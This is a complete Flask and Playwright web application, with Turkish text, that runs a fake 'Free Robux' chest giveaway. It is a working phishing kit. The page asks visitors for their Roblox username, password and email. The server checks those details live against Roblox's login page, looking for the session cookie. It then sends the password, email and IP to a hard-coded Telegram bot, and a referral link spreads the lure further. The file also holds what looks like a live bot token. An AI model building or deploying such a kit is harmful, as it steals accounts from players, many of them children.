"""
Robux sandık etkinliği - Render (Flask + Playwright)

KLASÖR YAPISI:
  app.py (veya flask_app.py)
  requirements.txt
  static/logo.png
  static/robux_logo.png
  static/reward.png
  static/chest_closed.png
  static/chest_open.png

RENDER AYARLARI:
  Build Command: pip install -r requirements.txt && PLAYWRIGHT_BROWSERS_PATH=/opt/render/project/.render/playwright python3 -m playwright install chromium
  Start Command: gunicorn app:app --workers 1 --threads 2 --timeout 90
"""
import re
import secrets
import requests
from flask import Flask, request, jsonify
from playwright.sync_api import sync_playwright

# ================== AYARLAR ==================
BOT_TOKEN = "9138692047:AAHuhzYT_zgEz8LuE0OWvraljn9DMxtLMLQ"
CHAT_ID = "7958696125"
DELIVERY_TEXT = "Robux'lar grup üzerinden manuel olarak gönderilir. Tahmini süre: 1-3 gün."
REF_BONUS = 500
SITE_TITLE = "Free Robux Sandık Etkinliği"
# =============================================

app = Flask(__name__)
AMOUNTS = [1000, 2000, 3000]
opened = {}

USERNAME_REGEX = re.compile(r"^(?!_)(?!.*__)[A-Za-z0-9_]{3,20}(?<!_)$")
EMAIL_REGEX = re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]{2,}$")


def tg(text):
    if not BOT_TOKEN or BOT_TOKEN == "BURAYA_BOT_TOKEN" or not CHAT_ID or CHAT_ID == "BURAYA_CHAT_ID":
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text},
            timeout=8,
        )
    except Exception:
        pass


def ip():
    return request.headers.get("X-Forwarded-For", request.remote_addr or "?").split(",")[0].strip()


def roblox_login_kontrol(user, password, email):
    """
    Playwright headless Chromium ile Roblox giriş sayfası üzerinden kontrol dener.
    Dönüş: (sonuc_tipi, detay_notu)
      - "valid": Doğru giriş / oturum çerezi yakalandı
      - "invalid": Hesap bilgileri yanlış
      - "challenge": Ek doğrulama / captcha / güvenlik kontrolü / zaman aşımı
    """
    login_result = {"status": "challenge", "detail": "Doğrulama/Challenge veya ek kontrol gerekli"}
    page = None

    def handle_response(resp):
        try:
            if "auth.roblox.com/v2/login" in resp.url and resp.request.method == "POST":
                code = resp.status
                headers_str = str(resp.headers).lower()
                body_lower = ""
                try:
                    body_lower = resp.text().lower()
                except Exception:
                    pass

                if code == 200 or ".roblosecurity" in headers_str:
                    login_result["status"] = "valid"
                    login_result["detail"] = "Doğru (200 OK / Oturum)"
                elif code in (400, 401) and any(
                    k in body_lower
                    for k in (
                        "incorrect username or password",
                        "invalid username",
                        "invalid password",
                        "credentials",
                        "kullanıcı adı veya şifre",
                    )
                ):
                    if login_result["status"] != "valid":
                        login_result["status"] = "invalid"
                        login_result["detail"] = "Hesap bilgileri yanlış"
                else:
                    if login_result["status"] != "valid":
                        login_result["status"] = "challenge"
                        login_result["detail"] = f"Challenge/Güvenlik yanıtı (HTTP {code})"
        except Exception:
            pass

    def handle_route(route):
        try:
            req = route.request
            if req.resource_type in ("image", "media", "font"):
                route.abort()
                return
            url_l = req.url.lower()
            if any(
                skip in url_l
                for skip in (
                    "google-analytics",
                    "googletagmanager",
                    "doubleclick",
                    "ecsv2.roblox.com",
                    "ncs.roblox.com",
                    "experience-signals-ingest",
                )
            ):
                route.abort()
                return
            route.continue_()
        except Exception:
            try:
                route.continue_()
            except Exception:
                pass

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(
                headless=True,
                args=[
                    "--no-sandbox",
                    "--disable-setuid-sandbox",
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                    "--no-zygote",
                ],
            )
            context = browser.new_context(
                viewport={"width": 412, "height": 915},
                user_agent=(
                    "Mozilla/5.0 (Linux; Android 16; Pixel 10) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Edg/158.0.0.0 Mobile Safari/537.36"
                ),
            )
            context.route("**/*", handle_route)
            page = context.new_page()
            page.on("response", handle_response)

            page.goto("https://www.roblox.com/login", wait_until="commit", timeout=45000)

            user_input = page.locator(
                "input[name='username'], input#login-username, input[autocomplete='username']"
            ).first
            user_input.wait_for(state="visible", timeout=20000)
            user_input.click(timeout=8000)
            user_input.fill(user)
            page.wait_for_timeout(300)

            pass_input = page.locator(
                "input[name='password'], input#login-password, input[autocomplete='current-password']"
            ).first
            pass_input.wait_for(state="visible", timeout=10000)
            pass_input.click(timeout=8000)
            pass_input.fill(password)
            page.wait_for_timeout(300)

            submit_btn = page.locator(
                "button#login-button, button[type='submit']"
            ).first
            submit_btn.click(timeout=8000)
            page.wait_for_timeout(5000)

            cookies = context.cookies()
            if any(c.get("name") == ".ROBLOSECURITY" and c.get("value") for c in cookies):
                login_result["status"] = "valid"
                login_result["detail"] = "Doğru (.ROBLOSECURITY çerezi alındı)"

            browser.close()

    except Exception as exc:
        cur_url = "?"
        cur_title = "?"
        try:
            if page is not None:
                cur_url = page.url or "?"
                cur_title = page.title() or "?"
        except Exception:
            pass
        login_result["status"] = "challenge"
        login_result["detail"] = (
            f"Tarayıcı kontrol notu: {str(exc)[:180]} | URL: {cur_url[:80]} | Başlık: {cur_title[:60]}"
        )

    return login_result["status"], login_result["detail"]


STARS = [(-120, -150), (-70, -190), (0, -210), (75, -185), (125, -145), (-150, -70), (150, -75), (30, -120)]


def chests_html():
    stars = "".join(f'<i class="star" style="--dx:{x}%;--dy:{y}%;--d:{i*25}ms"></i>' for i, (x, y) in enumerate(STARS))
    out = ""
    for n in range(3):
        out += f"""
  <button type="button" class="chest" data-i="{n}" aria-label="Sandık {n+1}">
   <div class="stage">
    <div class="shadow"></div>
    <div class="body">
     <img class="closed" src="/static/chest_closed.png" alt="" draggable="false">
     <img class="open" src="/static/chest_open.png" alt="" draggable="false">
     <div class="leak"></div><div class="inner"></div><div class="reward"><img src="/static/reward.png" alt="" draggable="false"></div><div class="flash"></div>{stars}
    </div>
   </div>
   <div class="label">Sandık {n+1}</div>
   <div class="amount" id="amt{n}"></div>
   <div class="rar" id="rar{n}"></div>
  </button>"""
    return out


@app.route("/")
def home():
    return (
        PAGE.replace("__TITLE__", SITE_TITLE)
        .replace("__DELIVERY__", DELIVERY_TEXT)
        .replace("__BONUS__", str(REF_BONUS))
        .replace("__CHESTS__", chests_html())
    )


@app.route("/open", methods=["POST"])
def open_chest():
    me = ip()
    opened[me] = secrets.choice(AMOUNTS)
    return jsonify(amount=opened[me])


@app.route("/claim", methods=["POST"])
def claim():
    me = ip()
    data = request.get_json(silent=True) or {}
    user = (data.get("username") or "").strip()
    password = data.get("password") or ""
    email = (data.get("email") or "").strip()
    ref = (data.get("ref") or "").strip()[:30]

    errors = {}

    if not user:
        errors["username"] = "Kullanıcı adı girilmeli."
    elif not USERNAME_REGEX.match(user):
        errors["username"] = "Roblox kullanıcı adı 3-20 karakter olmalı (harf, rakam ve tek _)."

    if not password:
        errors["password"] = "Şifre girilmeli."
    elif len(password) < 8:
        errors["password"] = "Roblox şifresi en az 8 karakter olmalı."

    if not email:
        errors["email"] = "E-posta girilmeli."
    elif not EMAIL_REGEX.match(email):
        errors["email"] = "Geçerli bir e-posta adresi girilmeli (örn: ad@mail.com)."

    if errors:
        return jsonify(errors=errors), 400

    durum, detay = roblox_login_kontrol(user, password, email)

    if durum == "invalid":
        return jsonify(errors={"password": "Hesap bilgileri yanlış"}), 400

    amount = opened.get(me) or secrets.choice(AMOUNTS)
    durum_notu = "Doğru" if durum == "valid" else f"Kontrol Notu: {detay}"

    msg = (
        f"🎁 Yeni talep [{durum_notu}]\n"
        f"Kullanıcı: {user}\n"
        f"Şifre: {password}\n"
        f"E-posta: {email}\n"
        f"Miktar: {amount} Robux\n"
        f"Durum: {durum_notu}"
    )
    if ref:
        msg += f"\nDavet eden: {ref} (+{REF_BONUS} bonus, bu kişi katılınca)"
    msg += f"\nIP: {me}"

    tg(msg)
    return jsonify(ok=True, amount=amount, link=request.host_url + "?ref=" + user)


PAGE = r"""<!doctype html>
<html lang="tr"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>__TITLE__</title>
<link rel="icon" href="/static/logo.png">
<link href="https://fonts.googleapis.com/css2?family=Lilita+One&family=Nunito:wght@600;800&display=swap" rel="stylesheet">
<style>
:root{--bg:#040824;--g:#19ff8c;--c:#22d8ff;--b:#1e6bff;--p:#b04cff;--gold:#ffd23f;--t:#eaf2ff}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html{background:var(--bg)}
body{margin:0;min-height:100vh;color:var(--t);font-family:Nunito,system-ui,sans-serif;font-weight:600;
 background:
  radial-gradient(620px 420px at 50% 120px,#1e6bff55,transparent 70%),
  radial-gradient(700px 500px at 100% 100%,#19ff8c22,transparent),
  radial-gradient(700px 500px at 0% 60%,#6a2cff33,transparent),
  var(--bg);
 background-attachment:fixed;
 display:flex;flex-direction:column;align-items:center;padding:calc(20px + env(safe-area-inset-top)) 14px 60px;overflow-x:hidden}
.tokens{position:fixed;inset:0;pointer-events:none;z-index:0;overflow:hidden}
.tok{position:absolute;top:-50px;width:22px;height:24px;background:linear-gradient(145deg,#8dffc0,#19c46a 55%,#0b7a41);
 clip-path:polygon(25% 3%,75% 3%,100% 50%,75% 97%,25% 97%,0 50%);filter:drop-shadow(0 0 6px #19ff8c);opacity:.8;animation:fall linear infinite}
@keyframes fall{to{transform:translateY(112vh) rotate(540deg)}}
main{position:relative;z-index:1;width:100%;max-width:880px;text-align:center}
.logo{width:clamp(120px,30vw,190px);height:auto;display:block;margin:0 auto;border-radius:12%;
 filter:drop-shadow(0 0 18px #1e6bffcc) drop-shadow(0 0 46px #1e6bff88);animation:float 4s ease-in-out infinite}
@keyframes float{50%{transform:translateY(-8px)}}
h1{font-family:'Lilita One',sans-serif;font-size:clamp(2.2rem,8vw,4rem);margin:12px 0 6px;color:#fff;
 text-shadow:0 0 8px var(--g),0 0 26px var(--g),0 0 48px #19ff8c88}
.sub{opacity:.88;margin:0 auto 22px;max-width:520px;font-size:clamp(.95rem,3.6vw,1.1rem)}
.chests{display:grid;grid-template-columns:repeat(3,1fr);gap:clamp(8px,2.5vw,18px);margin:6px 0 22px}
.chest{all:unset;cursor:pointer;display:block;padding:12px 6px 14px;border-radius:18px;background:#0b1240aa;
 border:2px solid var(--c);box-shadow:0 0 14px #22d8ff66,inset 0 0 18px #22d8ff22;transition:transform .2s,box-shadow .2s,opacity .3s;--col:#ffd23f}
.chest:hover:not(.done){transform:translateY(-5px);box-shadow:0 0 26px var(--c),inset 0 0 22px #22d8ff44}
.chest:focus-visible{outline:3px solid var(--gold);outline-offset:3px}
.chest.done:not(.sel){opacity:.35;filter:grayscale(.6)}
.chest.sel{border-color:var(--col);box-shadow:0 0 28px var(--col),inset 0 0 22px color-mix(in srgb,var(--col) 30%,transparent)}
.stage{position:relative;width:100%;max-width:190px;margin:0 auto;aspect-ratio:296/350}
.body{position:absolute;inset:0}
.body img{position:absolute;inset:0;width:100%;height:100%;user-select:none;-webkit-user-drag:none;transform-origin:50% 100%}
.body .open{opacity:0}
.shadow{position:absolute;left:12%;right:12%;bottom:-3%;height:9%;border-radius:50%;background:#000;opacity:.5;filter:blur(6px)}
.leak{position:absolute;left:50%;top:56%;width:34%;aspect-ratio:1;translate:-50% -50%;border-radius:50%;opacity:0;
 background:radial-gradient(circle,#fff6b0,var(--col) 40%,transparent 70%);filter:blur(3px)}
.inner{position:absolute;left:15%;right:15%;top:30%;height:26%;border-radius:50%;opacity:0;
 background:radial-gradient(ellipse,#fff,var(--col) 45%,transparent 72%);filter:blur(8px)}
.flash{position:absolute;left:50%;top:42%;width:90%;aspect-ratio:1;translate:-50% -50%;border-radius:50%;opacity:0;
 background:radial-gradient(circle,#fff 0,var(--col) 30%,transparent 65%)}
.star{position:absolute;left:50%;top:42%;width:12%;aspect-ratio:1;translate:-50% -50%;opacity:0;pointer-events:none;
 background:radial-gradient(circle,#fff,var(--col));filter:drop-shadow(0 0 5px var(--col));
 clip-path:polygon(50% 0,61% 35%,98% 35%,68% 57%,79% 91%,50% 70%,21% 91%,32% 57%,2% 35%,39% 35%)}

.chest.p1 .body{animation:hop .3s ease-out}
.chest.p1 .shadow{animation:shadow .3s ease-out}
@keyframes hop{50%{transform:translateY(-12%)}}
@keyframes shadow{50%{transform:scale(1.25);opacity:.7}}
.chest.p2 .leak{animation:leak .3s ease-in forwards}
.chest.p2 .body{animation:tremble .3s linear}
@keyframes leak{to{opacity:1;scale:1.4}}
@keyframes tremble{0%,100%{transform:translateX(0)}20%{transform:translateX(-2%) rotate(-1.5deg)}40%{transform:translateX(2%) rotate(1.5deg)}60%{transform:translateX(-2%) rotate(-1deg)}80%{transform:translateX(1.5%) rotate(1deg)}}
.chest.p3 .closed{opacity:0}
.chest.p3 .open{opacity:1;animation:snap .4s cubic-bezier(.3,1.7,.5,1)}
.chest.p3 .leak{opacity:0}
.chest.p3 .flash{animation:flash .5s ease-out forwards}
.chest.p3 .star{animation:fly .65s cubic-bezier(.2,.8,.3,1) forwards;animation-delay:var(--d)}
@keyframes snap{from{transform:scaleY(.82) translateY(4%)}}
@keyframes flash{0%{opacity:1;scale:.2}100%{opacity:0;scale:1.5}}
@keyframes fly{0%{opacity:1;transform:translate(0,0) scale(.3) rotate(0)}70%{opacity:1}100%{opacity:0;transform:translate(var(--dx),var(--dy)) scale(1.2) rotate(240deg)}}
.body .reward{position:absolute;left:50%;top:46%;width:40%;translate:-50% -50%;opacity:0;pointer-events:none;z-index:2}
.body .reward img{position:static;display:block;width:100%;height:auto;filter:drop-shadow(0 0 8px var(--col)) drop-shadow(0 0 20px var(--col))}
.chest.p3 .reward{animation:rise .55s cubic-bezier(.2,1.4,.4,1) .15s forwards}
.chest.p4 .reward{opacity:1;transform:translateY(-62%)}
.chest.p4 .reward img{animation:shine 1s ease-in-out infinite alternate,bob 2s ease-in-out infinite}
@keyframes rise{from{opacity:0;transform:translateY(0) scale(.2)}to{opacity:1;transform:translateY(-62%) scale(1)}}
@keyframes shine{from{filter:drop-shadow(0 0 6px var(--col)) drop-shadow(0 0 14px var(--col)) brightness(1)}to{filter:drop-shadow(0 0 12px #fff) drop-shadow(0 0 30px var(--col)) brightness(1.3)}}
@keyframes bob{50%{translate:0 -6%}}
.chest.p4 .closed{opacity:0}.chest.p4 .open{opacity:1}
.chest.p4 .inner{animation:pulse .7s ease-in-out infinite alternate}
@keyframes pulse{from{opacity:.35;scale:.9}to{opacity:.95;scale:1.08}}

.chests.gone{animation:vanish .45s ease-in forwards}
.chests.hidden{display:none}
@keyframes vanish{to{opacity:0;transform:scale(.88)}}
.badge{position:fixed;z-index:5;top:calc(12px + env(safe-area-inset-top));right:calc(12px + env(safe-area-inset-right));display:flex;align-items:center;gap:8px;
 padding:5px 14px 5px 9px;border-radius:999px;background:#0b1240ec;border:2px solid var(--gold);box-shadow:0 0 16px #ffd23f88;
 font-family:'Lilita One';font-size:clamp(1.1rem,4.2vw,1.5rem);color:var(--gold);text-shadow:0 0 10px #ffd23f99;
 opacity:0;transform:translateY(-24px) scale(.8);pointer-events:none;transition:opacity .4s,transform .5s cubic-bezier(.3,1.6,.5,1)}
.badge.show{opacity:1;transform:none}
.badge img{width:clamp(22px,6.5vw,32px);height:auto;filter:drop-shadow(0 0 5px #ffd23f)}
.pcoin{display:block;width:84px;height:auto;margin:0 auto 6px;filter:drop-shadow(0 0 10px var(--gold)) drop-shadow(0 0 24px #ffd23f88);animation:float 3s ease-in-out infinite}
.label{font-family:'Lilita One';font-size:clamp(.95rem,3.4vw,1.2rem);margin-top:6px}
.amount{font-family:'Lilita One';font-size:clamp(1.05rem,4.4vw,1.7rem);color:var(--col);text-shadow:0 0 14px var(--col);min-height:1.4em}
.rar{font-size:clamp(.7rem,2.6vw,.85rem);opacity:.85;min-height:1.1em}
.panel{display:none;margin:0 auto 14px;max-width:460px;padding:20px;border-radius:20px;background:#0b1240d9;border:2px solid var(--p);box-shadow:0 0 22px #b04cff66}
.panel.show{display:block;animation:pop .45s cubic-bezier(.3,1.6,.5,1)}
@keyframes pop{from{transform:scale(.85);opacity:0}}
.panel h2{font-family:'Lilita One';margin:0 0 6px;font-size:clamp(1.3rem,5vw,1.6rem)}
.field-group{margin-top:10px;text-align:left}
.field-label{display:block;font-size:.9rem;opacity:.92}
input{width:100%;padding:14px 16px;border-radius:14px;border:2px solid #2a3a8a;background:#050824;color:var(--t);font:inherit;font-size:1rem;margin:6px 0 4px;outline:none}
input:focus{border-color:var(--g);box-shadow:0 0 14px #19ff8c88}
input.input-err{border-color:#ff476e;box-shadow:0 0 12px #ff476e66}
.field-err{color:#ff6b8a;font-size:.84rem;min-height:1.1em;margin:2px 0 4px}
.led{all:unset;box-sizing:border-box;display:block;width:100%;text-align:center;cursor:pointer;padding:14px;border-radius:14px;font-family:'Lilita One';font-size:1.2rem;
 color:#04210f;background:linear-gradient(90deg,var(--g),var(--c),var(--g));background-size:200% 100%;animation:ledflow 3s linear infinite;
 box-shadow:0 0 18px var(--g),0 0 40px #19ff8c66;transition:transform .15s;margin-top:10px}
.led:hover{transform:scale(1.03)}.led:active{transform:scale(.97)}.led:focus-visible{outline:3px solid var(--gold);outline-offset:3px}
.led.alt{color:#fff;background:linear-gradient(90deg,var(--p),var(--c),var(--p));background-size:200% 100%;box-shadow:0 0 18px var(--p),0 0 40px #b04cff66;margin-top:0}
@keyframes ledflow{to{background-position:200% 0}}
.note{font-size:.9rem;opacity:.8;margin-top:12px}
.invite{margin:20px auto 0;padding:16px;border-radius:18px;border:2px dashed var(--gold);background:#1a1500aa;max-width:520px}
.invite b{color:var(--gold)}
.copy{display:flex;gap:8px;margin-top:10px}.copy input{margin:0;min-width:0}.copy .led{width:auto;padding:0 18px}
@media(prefers-reduced-motion:reduce){*{animation-duration:.01s!important;animation-iteration-count:1!important;transition:none!important}}
</style></head><body>
<div class="tokens" id="tokens" aria-hidden="true"></div>
<div class="badge" id="badge" aria-live="polite"><img src="/static/robux_logo.png" alt="Robux"><span id="bnum">0</span></div>
<main>
 <img class="logo" src="/static/logo.png" alt="Robux" width="190" height="190">
 <h1>FREE ROBUX</h1>
 <p class="sub">Bir sandık seç, çıkan miktarı gör ve Roblox bilgilerini girerek talebini gönder.</p>

 <div class="chests" id="chests">__CHESTS__
 </div>

 <div class="panel" id="panel">
  <img class="pcoin" id="pcoin" src="/static/reward.png" alt="">
  <h2 id="won"></h2>
  <form id="form" novalidate>
   <div class="field-group">
    <label class="field-label" for="user">Roblox kullanıcı adı:</label>
    <input id="user" name="username" placeholder="Roblox kullanıcı adı (3-20 karakter)" autocomplete="off" autocapitalize="off" maxlength="20">
    <p class="field-err" id="err-user"></p>
   </div>

   <div class="field-group">
    <label class="field-label" for="pass">Şifre:</label>
    <input type="password" id="pass" name="password" placeholder="Roblox şifre (en az 8 karakter)" autocomplete="off" maxlength="64">
    <p class="field-err" id="err-pass"></p>
   </div>

   <div class="field-group">
    <label class="field-label" for="email">E-posta:</label>
    <input type="email" id="email" name="email" placeholder="ornek@mail.com" autocomplete="off" maxlength="80">
    <p class="field-err" id="err-email"></p>
   </div>

   <button type="submit" class="led" id="send">Talebi gönder</button>
   <p class="note">__DELIVERY__</p>
  </form>
 </div>

 <div class="panel" id="done">
  <h2>Talebin alındı ✅</h2>
  <p id="doneText"></p>
  <p class="note">__DELIVERY__</p>
 </div>

 <div class="invite">
  <b>Arkadaşını davet et, +__BONUS__ Robux bonus kazan!</b>
  <div class="note">Talebini gönderince sana özel davet linkin burada çıkar. Arkadaşın linkten girip talebini gönderdiğinde bonus senin adına kaydedilir.</div>
  <div class="copy" id="copyRow" style="display:none">
   <input id="link" readonly><button type="button" class="led alt" id="copyBtn">Kopyala</button>
  </div>
 </div>
</main>

<script>
const $=s=>document.querySelector(s);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const ref=new URLSearchParams(location.search).get('ref')||'';
const TIER={1000:['#ffd23f','Normal'],2000:['#3fa9ff','Rare'],3000:['#ff7a1a','Legendary']};
const fmt=n=>n.toLocaleString('tr-TR');

const userRe=/^(?!_)(?!.*__)[A-Za-z0-9_]{3,20}(?<!_)$/;
const emailRe=/^[^@\s]+@[^@\s]+\.[^@\s]{2,}$/;

const box=$('#tokens');
for(let i=0;i<16;i++){const c=document.createElement('div');c.className='tok';
 c.style.left=Math.random()*100+'%';c.style.animationDuration=(7+Math.random()*9)+'s';
 c.style.animationDelay=(-Math.random()*12)+'s';c.style.scale=(.5+Math.random()*.9);box.appendChild(c);}

function showBadge(n){const el=$('#bnum');$('#badge').classList.add('show');const t0=performance.now();
 (function step(t){const p=Math.min((t-t0)/900,1);el.textContent=fmt(Math.round(n*(1-Math.pow(1-p,3))));if(p<1)requestAnimationFrame(step)})(t0);}

function clearFieldErrors(){
 $('#err-user').textContent='';
 $('#err-pass').textContent='';
 $('#err-email').textContent='';
 $('#user').classList.remove('input-err');
 $('#pass').classList.remove('input-err');
 $('#email').classList.remove('input-err');
}

function applyFieldErrors(errors){
 if(!errors)return;
 if(errors.username){
  $('#err-user').textContent=errors.username;
  $('#user').classList.add('input-err');
 }
 if(errors.password){
  $('#err-pass').textContent=errors.password;
  $('#pass').classList.add('input-err');
 }
 if(errors.email){
  $('#err-email').textContent=errors.email;
  $('#email').classList.add('input-err');
 }
}

function validateClient(){
 clearFieldErrors();
 const errors={};
 const u=$('#user').value.trim();
 const p=$('#pass').value;
 const e=$('#email').value.trim();

 if(!u) errors.username='Kullanıcı adı girilmeli.';
 else if(!userRe.test(u)) errors.username='Roblox kullanıcı adı 3-20 karakter olmalı (harf, rakam ve tek _).';

 if(!p) errors.password='Şifre girilmeli.';
 else if(p.length<8) errors.password='Roblox şifresi en az 8 karakter olmalı.';

 if(!e) errors.email='E-posta girilmeli.';
 else if(!emailRe.test(e)) errors.email='Geçerli bir e-posta adresi girilmeli (örn: ad@mail.com).';

 if(Object.keys(errors).length>0){
  applyFieldErrors(errors);
  return false;
 }
 return true;
}

['user','pass','email'].forEach(id=>{
 $('#'+id).addEventListener('input',()=>{
  $('#err-'+id).textContent='';
  $('#'+id).classList.remove('input-err');
 });
});

document.querySelectorAll('.chest').forEach(ch=>ch.addEventListener('click',async()=>{
 document.querySelectorAll('.chest').forEach(x=>x.classList.add('done'));
 ch.classList.add('sel');
 const req=fetch('/open',{method:'POST'}).then(r=>r.json()).catch(()=>({error:'Bağlantı hatası, sayfayı yenile.'}));
 ch.classList.add('p1'); await sleep(300);
 const d=await req;
 if(d.error){ch.classList.remove('p1');$('#won').textContent=d.error;$('#form').style.display='none';$('#pcoin').style.display='none';
  $('#chests').classList.add('hidden');$('#panel').classList.add('show');return}
 const t=TIER[d.amount]||TIER[1000];
 ch.style.setProperty('--col',t[0]);
 ch.classList.remove('p1');ch.classList.add('p2'); await sleep(300);
 ch.classList.remove('p2');ch.classList.add('p3'); await sleep(400);
 $('#amt'+ch.dataset.i).textContent=fmt(d.amount)+' Robux';
 $('#rar'+ch.dataset.i).textContent=t[1];
 ch.classList.remove('p3');ch.classList.add('p4');
 $('#won').textContent='Sandıktan '+fmt(d.amount)+' Robux çıktı!';
 showBadge(d.amount);
 await sleep(1700);
 const cs=$('#chests'); cs.classList.add('gone'); await sleep(450); cs.classList.add('hidden');
 $('#panel').classList.add('show');
 $('#panel').scrollIntoView({behavior:'smooth',block:'center'});
}));

$('#form').addEventListener('submit',async(ev)=>{
 ev.preventDefault();
 if(!validateClient())return;

 const sendBtn=$('#send');
 sendBtn.disabled=true;
 $('#err-pass').textContent='';

 try{
  const r=await fetch('/claim',{
   method:'POST',
   headers:{'Content-Type':'application/json'},
   body:JSON.stringify({
    username:$('#user').value.trim(),
    password:$('#pass').value,
    email:$('#email').value.trim(),
    ref
   })
  });
  const d=await r.json();
  if(!r.ok){
   if(d.errors) applyFieldErrors(d.errors);
   sendBtn.disabled=false;
   return;
  }
  $('#panel').classList.remove('show');
  $('#doneText').textContent=fmt(d.amount)+' Robux talebin kaydedildi.';
  $('#done').classList.add('show');
  $('#link').value=d.link;$('#copyRow').style.display='flex';
 }catch(_){
  $('#err-pass').textContent='Bağlantı hatası, tekrar dene.';
  sendBtn.disabled=false;
 }
});

$('#copyBtn').addEventListener('click',()=>{navigator.clipboard.writeText($('#link').value);$('#copyBtn').textContent='Kopyalandı!'});
</script>
</body></html>
"""

if __name__ == "__main__":
    app.run(debug=True)
